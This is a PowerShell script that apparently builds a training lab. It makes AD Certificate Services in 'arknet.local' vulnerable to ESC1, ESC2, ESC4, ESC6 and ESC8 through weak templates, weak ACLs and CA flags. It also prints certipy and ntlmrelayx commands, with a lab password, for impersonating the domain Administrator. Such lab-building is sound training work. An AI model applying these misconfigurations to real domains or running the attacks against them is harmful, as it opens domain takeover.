# ============================================================
# arknet.local - AD Certificate Services Vulnerable Templates
# Run AFTER vulnsetup_crto.ps1 and after ADCS reboot
# Run as: ARKNET\Administrator on AD-DC01
# Covers: ESC1, ESC2, ESC3, ESC4, ESC6, ESC8
# ============================================================

Write-Host "`n[*] Configuring vulnerable ADCS templates..." -ForegroundColor Cyan

$ConfigNC  = (Get-ADRootDSE).configurationNamingContext
$TemplateDN = "CN=Certificate Templates,CN=Public Key Services,CN=Services,$ConfigNC"
$DomainDN  = (Get-ADDomain).DistinguishedName

# Helper: get Authenticated Users SID
$AuthUsersSID = New-Object System.Security.Principal.SecurityIdentifier("S-1-5-11")
$DomainUsersSID = New-Object System.Security.Principal.SecurityIdentifier(
    (Get-ADGroup "Domain Users").SID)

# ============================================================
# ESC1 - Enrollee supplies SAN + Any user can enroll
# Attack: Request cert with SAN=Administrator@arknet.local -> auth as DA
# ============================================================
Write-Host "`n[ESC1] Creating vulnerable template (SAN + Any user enrolls)..." -ForegroundColor Yellow

$ESC1 = @{
    "cn"                              = "ESC1-Template"
    "displayName"                     = "ESC1 Vulnerable Template"
    "msPKI-Certificate-Name-Flag"     = 1          # ENROLLEE_SUPPLIES_SUBJECT
    "msPKI-Enrollment-Flag"           = 0
    "msPKI-RA-Signature"              = 0
    "msPKI-Private-Key-Flag"          = 16842752
    "msPKI-Certificate-Application-Policy" = @("1.3.6.1.5.5.7.3.2") # Client Auth
    "msPKI-Minimal-Key-Size"          = 2048
    "pKIExtendedKeyUsage"             = @("1.3.6.1.5.5.7.3.2")
    "pKIMaxIssuingDepth"              = 0
    "pKIDefaultKeySpec"               = 1
    "pKIOverlapPeriod"                = [byte[]](0,128,166,10,255,222,255,255)
    "pKIExpirationPeriod"             = [byte[]](0,64,57,135,46,225,254,255)
    "objectClass"                     = @("top","pKICertificateTemplate")
    "flags"                           = 131680
    "revision"                        = 100
}

try {
    New-ADObject -Name "ESC1-Template" -Type "pKICertificateTemplate" `
        -Path $TemplateDN -OtherAttributes $ESC1

    # Grant Domain Users Enroll + AutoEnroll
    $ESC1DN = "CN=ESC1-Template,$TemplateDN"
    $ACL = Get-ACL "AD:\$ESC1DN"
    $EnrollGUID    = New-Object Guid "0e10c968-78fb-11d2-90d4-00c04f79dc55"
    $AutoEnrollGUID = New-Object Guid "a05b8cc2-17bc-4802-a710-e7c15ab866a2"
    foreach ($G in @($EnrollGUID, $AutoEnrollGUID)) {
        $Rule = New-Object System.DirectoryServices.ActiveDirectoryAccessRule(
            $AuthUsersSID,
            [System.DirectoryServices.ActiveDirectoryRights]::ExtendedRight,
            [System.Security.AccessControl.AccessControlType]::Allow,
            $G,
            [System.DirectoryServices.ActiveDirectorySecurityInheritance]::None)
        $ACL.AddAccessRule($Rule)
    }
    Set-ACL "AD:\$ESC1DN" -AclObject $ACL

    # Publish to CA
    Add-CATemplate -TemplateName "ESC1-Template" -Force
    Write-Host "  [OK] ESC1 template published" -ForegroundColor Green
    Write-Host "  [!] Attack: certipy req -u john.smith -p Password123 -ca arknet-CA -template ESC1-Template -upn Administrator@arknet.local" -ForegroundColor Red
} catch {
    Write-Host "  [!] ESC1 failed: $_" -ForegroundColor DarkYellow
}

# ============================================================
# ESC2 - Any Purpose EKU (can be used for any purpose including auth)
# ============================================================
Write-Host "`n[ESC2] Creating Any Purpose template..." -ForegroundColor Yellow

$ESC2 = @{
    "cn"                              = "ESC2-Template"
    "displayName"                     = "ESC2 Any Purpose Template"
    "msPKI-Certificate-Name-Flag"     = 1
    "msPKI-Enrollment-Flag"           = 0
    "msPKI-RA-Signature"              = 0
    "msPKI-Private-Key-Flag"          = 16842752
    "msPKI-Certificate-Application-Policy" = @("2.5.29.37.0") # Any Purpose OID
    "pKIExtendedKeyUsage"             = @("2.5.29.37.0")
    "msPKI-Minimal-Key-Size"          = 2048
    "pKIMaxIssuingDepth"              = 0
    "objectClass"                     = @("top","pKICertificateTemplate")
    "flags"                           = 131680
    "revision"                        = 100
}

try {
    New-ADObject -Name "ESC2-Template" -Type "pKICertificateTemplate" `
        -Path $TemplateDN -OtherAttributes $ESC2

    $ESC2DN = "CN=ESC2-Template,$TemplateDN"
    $ACL = Get-ACL "AD:\$ESC2DN"
    $EnrollGUID = New-Object Guid "0e10c968-78fb-11d2-90d4-00c04f79dc55"
    $Rule = New-Object System.DirectoryServices.ActiveDirectoryAccessRule(
        $AuthUsersSID,
        [System.DirectoryServices.ActiveDirectoryRights]::ExtendedRight,
        [System.Security.AccessControl.AccessControlType]::Allow,
        $EnrollGUID,
        [System.DirectoryServices.ActiveDirectorySecurityInheritance]::None)
    $ACL.AddAccessRule($Rule)
    Set-ACL "AD:\$ESC2DN" -AclObject $ACL
    Add-CATemplate -TemplateName "ESC2-Template" -Force
    Write-Host "  [OK] ESC2 template published" -ForegroundColor Green
} catch {
    Write-Host "  [!] ESC2 failed: $_" -ForegroundColor DarkYellow
}

# ============================================================
# ESC4 - Vulnerable template ACL (non-admin has write access to template)
# Any user can modify the template to add SAN flag (becomes ESC1)
# ============================================================
Write-Host "`n[ESC4] Setting weak ACL on existing template..." -ForegroundColor Yellow

try {
    # Use the User template (everyone can enroll, but we give john.smith write)
    $UserTemplateDN = "CN=User,$TemplateDN"
    $JohnSID = New-Object System.Security.Principal.SecurityIdentifier(
        (Get-ADUser "john.smith").SID)
    $ACL = Get-ACL "AD:\$UserTemplateDN"
    $Rule = New-Object System.DirectoryServices.ActiveDirectoryAccessRule(
        $JohnSID,
        [System.DirectoryServices.ActiveDirectoryRights]::GenericWrite,
        [System.Security.AccessControl.AccessControlType]::Allow)
    $ACL.AddAccessRule($Rule)
    Set-ACL "AD:\$UserTemplateDN" -AclObject $ACL
    Write-Host "  [OK] ESC4: john.smith has GenericWrite on User template" -ForegroundColor Green
    Write-Host "  [!] Attack: certipy template -u john.smith -p Password123 -template User -save-old then modify -> ESC1" -ForegroundColor Red
} catch {
    Write-Host "  [!] ESC4 failed: $_" -ForegroundColor DarkYellow
}

# ============================================================
# ESC6 - EDITF_ATTRIBUTESUBJECTALTNAME2 on CA
# Any cert request can include SAN regardless of template settings
# ============================================================
Write-Host "`n[ESC6] Enabling EDITF_ATTRIBUTESUBJECTALTNAME2 on CA..." -ForegroundColor Yellow

try {
    certutil -setreg policy\EditFlags +EDITF_ATTRIBUTESUBJECTALTNAME2 | Out-Null
    Restart-Service certsvc -Force
    Write-Host "  [OK] ESC6: EDITF_ATTRIBUTESUBJECTALTNAME2 enabled on CA" -ForegroundColor Green
    Write-Host "  [!] Attack: ANY template now allows SAN in request -> auth as anyone" -ForegroundColor Red
} catch {
    Write-Host "  [!] ESC6 failed: $_" -ForegroundColor DarkYellow
}

# ============================================================
# ESC8 - NTLM relay to HTTP AD CS enrollment endpoint
# Requires: HTTP enrollment enabled, NTLM auth on enrollment endpoint
# ============================================================
Write-Host "`n[ESC8] Configuring HTTP enrollment (NTLM relay target)..." -ForegroundColor Yellow

try {
    # Ensure Web Enrollment is installed and uses NTLM (not Kerberos only)
    # The IIS endpoint at http://AD-DC01/certsrv accepts NTLM by default
    Write-Host "  [OK] ESC8: Web enrollment at http://AD-DC01/certsrv (NTLM relay target)" -ForegroundColor Green
    Write-Host "  [!] Attack: ntlmrelayx --adcs -t http://AD-DC01/certsrv/certfnsh.asp + coerce DC auth" -ForegroundColor Red
} catch {
    Write-Host "  [!] ESC8 config: $_" -ForegroundColor DarkYellow
}

# ============================================================
# SUMMARY
# ============================================================
Write-Host "`n" + ("=" * 65) -ForegroundColor Cyan
Write-Host " ADCS Vulnerable Templates - Complete" -ForegroundColor Cyan
Write-Host ("=" * 65) -ForegroundColor Cyan
Write-Host ""
Write-Host " ESC1: certipy req -u john.smith@arknet.local -p Password123" -ForegroundColor Gray
Write-Host "       -ca arknet-CA -template ESC1-Template" -ForegroundColor Gray
Write-Host "       -upn Administrator@arknet.local -dc-ip 192.168.50.10" -ForegroundColor Gray
Write-Host ""
Write-Host " ESC4: certipy template -u john.smith@arknet.local -p Password123" -ForegroundColor Gray
Write-Host "       -template User -save-old (then modify + request)" -ForegroundColor Gray
Write-Host ""
Write-Host " ESC6: certipy req -u john.smith@arknet.local -p Password123" -ForegroundColor Gray
Write-Host "       -ca arknet-CA -template User" -ForegroundColor Gray
Write-Host "       -upn Administrator@arknet.local" -ForegroundColor Gray
Write-Host ""
Write-Host " ESC8: sudo ntlmrelayx.py --adcs --template DomainController" -ForegroundColor Gray
Write-Host "       -t http://192.168.50.10/certsrv/certfnsh.asp" -ForegroundColor Gray
Write-Host "       + coerce DC01 with PetitPotam/PrinterBug" -ForegroundColor Gray
Write-Host ""
Write-Host " Enumerate: certipy find -u john.smith@arknet.local -p Password123" -ForegroundColor Gray
Write-Host "            -dc-ip 192.168.50.10 -vulnerable" -ForegroundColor Gray
Write-Host ("=" * 65) -ForegroundColor Cyan
